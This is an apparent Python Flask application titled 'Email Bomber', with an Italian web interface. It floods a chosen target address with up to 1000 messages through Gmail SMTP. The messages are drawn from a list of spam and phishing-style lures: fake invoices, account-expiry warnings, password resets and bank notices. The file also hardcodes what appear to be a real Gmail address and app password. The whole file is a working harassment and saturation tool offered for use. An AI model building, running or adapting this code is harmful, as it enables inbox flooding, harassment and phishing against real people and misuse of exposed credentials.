from flask import Flask, request, jsonify
import smtplib
import time
import threading
import random
import os

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'zpkevvprppdzouyn'

stats = {}

SPAM_MESSAGES = [
    ("Offerta esclusiva!", "Hai vinto un premio! Clicca qui"),
    ("Fattura n." + str(random.randint(1000,9999)), "In allegato la fattura"),
    ("Ordine confermato", "Ordine #" + str(random.randint(100,999)) + " confermato"),
    ("Account in scadenza", "Verifica il tuo account entro 24h"),
    ("Newsletter settimanale", "Iscriviti alla nostra newsletter"),
    ("Promo Amazon", "Sconti fino al 70% solo oggi"),
    ("Password reset", "Reimposta la tua password"),
    ("Concorso TikTok", "Hai vinto un iPhone! Partecipa"),
    ("Bollettino medico", "Il tuo referto e pronto"),
    ("Notifica banca", "Movimento sul tuo conto corrente")
]

def send_email(to_email, subject, message):
    try:
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(MY_EMAIL, MY_PASSWORD)
        msg = f"Subject: {subject}\n\n{message}"
        server.sendmail(MY_EMAIL, to_email, msg)
        server.quit()
        return True
    except Exception as e:
        print(f"Errore: {e}")
        return False

def bomber(email, count, delay):
    sent = 0
    stats[email] = {"sent": 0, "total": count, "status": "running"}
    for i in range(count):
        subject, message = random.choice(SPAM_MESSAGES)
        if send_email(email, subject, message):
            sent += 1
            stats[email]["sent"] = sent
        time.sleep(delay)
    stats[email]["status"] = "done"

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html lang="it">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Email Bomber</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:-apple-system,sans-serif;background:#0a0a0a;color:#fff;min-height:100vh;padding:20px}
        .header{text-align:center;padding:30px 0}
        .header h1{font-size:28px;color:#ff4444}
        .header p{color:#666;margin-top:8px}
        .card{background:#1a1a1a;border-radius:16px;padding:24px;margin:20px auto;max-width:400px;border:1px solid #333}
        label{display:block;font-size:13px;color:#888;margin-bottom:8px}
        input,select{width:100%;padding:14px;background:#0a0a0a;border:1px solid #333;border-radius:10px;color:#fff;font-size:16px;margin-bottom:16px}
        input:focus{border-color:#ff4444;outline:none}
        .btn{width:100%;padding:16px;background:linear-gradient(135deg,#ff4444,#ff8800);border:none;border-radius:12px;color:#fff;font-size:18px;font-weight:bold;cursor:pointer}
        .btn:disabled{opacity:0.5}
        .progress{margin-top:20px;display:none}
        .bar{height:8px;background:#333;border-radius:4px;overflow:hidden}
        .fill{height:100%;background:linear-gradient(135deg,#ff4444,#ff8800);transition:width 0.3s;width:0%}
        .counter{text-align:center;margin-top:10px;font-size:24px;color:#ff4444}
        .log{margin-top:16px;background:#0a0a0a;border-radius:10px;padding:12px;max-height:200px;overflow-y:auto;font-size:12px;font-family:monospace}
        .log .ok{color:#44ff44}
        .log .err{color:#ff4444}
    </style>
</head>
<body>
    <div class="header">
        <h1>Email Bomber</h1>
        <p>Saturation attack</p>
    </div>
    <div class="card">
        <label>Email destinatario</label>
        <input type="email" id="email" placeholder="target@gmail.com">
        <label>Quantita email</label>
        <select id="count">
            <option value="100">100</option>
            <option value="500">500</option>
            <option value="1000">1000</option>
        </select>
        <button class="btn" onclick="startBomb()" id="btn">BOMBARDA</button>
        <div class="progress" id="prog">
            <div class="bar"><div class="fill" id="fill"></div></div>
            <div class="counter" id="cnt">0 / 0</div>
        </div>
        <div class="log" id="log"></div>
    </div>
    <script>
        function addLog(msg,ok){
            var l=document.getElementById("log");
            l.innerHTML+='<div class="'+(ok?'ok':'err')+'">'+msg+'</div>';
            l.scrollTop=l.scrollHeight;
        }
        function startBomb(){
            var email=document.getElementById("email").value;
            var count=document.getElementById("count").value;
            if(!email){alert("Metti un email!");return;}
            document.getElementById("btn").disabled=true;
            document.getElementById("prog").style.display="block";
            addLog("Avvio bombardamento su "+email+"...",true);
            fetch("/bomb",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({email:email,count:parseInt(count)})})
            .then(function(r){return r.json()})
            .then(function(d){
                if(d.ok){checkProgress(email);}
                else{addLog("Errore: "+d.error,false);document.getElementById("btn").disabled=false;}
            })
            .catch(function(e){addLog("Errore: "+e,false);document.getElementById("btn").disabled=false;});
        }
        function checkProgress(email){
            fetch("/status?email="+encodeURIComponent(email))
            .then(function(r){return r.json()})
            .then(function(d){
                var s=d.stats||{};
                var sent=s.sent||0;
                var total=s.total||1;
                var pct=Math.round(sent/total*100);
                document.getElementById("fill").style.width=pct+"%";
                document.getElementById("cnt").textContent=sent+" / "+total;
                addLog("Inviatese: "+sent+"/"+total,true);
                if(s.status==="running"){setTimeout(function(){checkProgress(email);},3000);}
                else{addLog("Completato!",true);document.getElementById("btn").disabled=false;}
            })
            .catch(function(){setTimeout(function(){checkProgress(email);},3000);});
        }
    </script>
</body>
</html>'''

@app.route('/bomb', methods=['POST'])
def bomb():
    d = request.json
    email = d.get('email', '')
    count = d.get('count', 100)
    if not email:
        return jsonify({'ok': False, 'error': 'Email mancante'})
    thread = threading.Thread(target=bomber, args=(email, count, 0.5))
    thread.daemon = True
    thread.start()
    return jsonify({'ok': True})

@app.route('/status')
def status():
    email = request.args.get('email', '')
    s = stats.get(email, {})
    return jsonify({'stats': s})

@app.route('/test')
def test():
    ok = send_email(MY_EMAIL, 'Test Bomber', 'Email bomber funziona!')
    return jsonify({'ok': ok, 'message': 'Email inviata!' if ok else 'Errore invio'})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)